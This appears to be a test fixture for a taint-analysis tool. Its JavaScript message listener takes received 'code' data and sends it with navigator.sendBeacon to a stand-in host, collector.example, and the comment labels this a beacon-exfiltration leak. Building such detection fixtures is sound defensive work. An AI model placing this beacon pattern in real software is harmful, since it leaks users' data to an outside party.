// Taint fixture 17: beacon exfiltration — LEAK (beacon-exfiltration,
// PARTIALLY_RESOLVED: the analyst must confirm the host is untrusted).
window.addEventListener('message', (event) => {
  if (event.origin !== window.location.origin) return;
  const code = event.data.code;
  navigator.sendBeacon('https://collector.example/beacon', JSON.stringify({ code: code }));
});
